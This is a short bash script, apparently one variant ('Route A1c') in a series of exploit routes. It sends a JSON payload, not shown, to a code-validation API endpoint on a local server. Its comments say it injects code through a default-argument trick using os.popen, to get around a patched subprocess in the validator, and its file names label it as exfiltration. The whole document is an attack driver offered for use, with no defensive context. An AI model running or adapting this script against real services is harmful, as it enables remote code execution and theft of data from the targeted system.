#!/usr/bin/env bash
# Route A1c: default-argument trick using os.popen instead of subprocess.
# Use when subprocess is patched or unavailable in the validator process.
# Usage: ./run_exfil_a1c.sh [BASE_URL]
set -u
BASE="${1:-http://127.0.0.1:17860}"
DIR="$(cd "$(dirname "$0")" && pwd)"
curl -sS -i -X POST -H 'Content-Type: application/json' \
  --data-binary @"$DIR/exfil_a1c_validate_ospopen.json" "$BASE/api/v1/validate/code"
